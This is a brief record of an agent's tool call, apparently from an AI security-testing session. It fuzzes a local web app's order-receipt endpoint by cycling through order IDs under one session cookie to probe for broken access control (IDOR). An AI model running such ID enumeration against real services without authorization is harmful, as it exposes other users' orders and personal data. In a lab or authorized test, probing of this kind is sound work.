# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"枚举回执接口订单 ID 判断是否存在越权","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":5,"fuzztag":true,"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxMDAzMn0.aw1xEw._q8Kc7yh1yH6sXjaObUQVzsaErA"},"max-body-size":1200,"max-requests":12,"timeout":10,"url":"http://127.0.0.1:32909/order/{{params(id)}}/receipt","variables":{"id":["300123","300214","300327","300481","300122","300124","300215","300328","300482","300000","300001","1"]}},"identifier":"fuzz_receipt_order_id"}
```

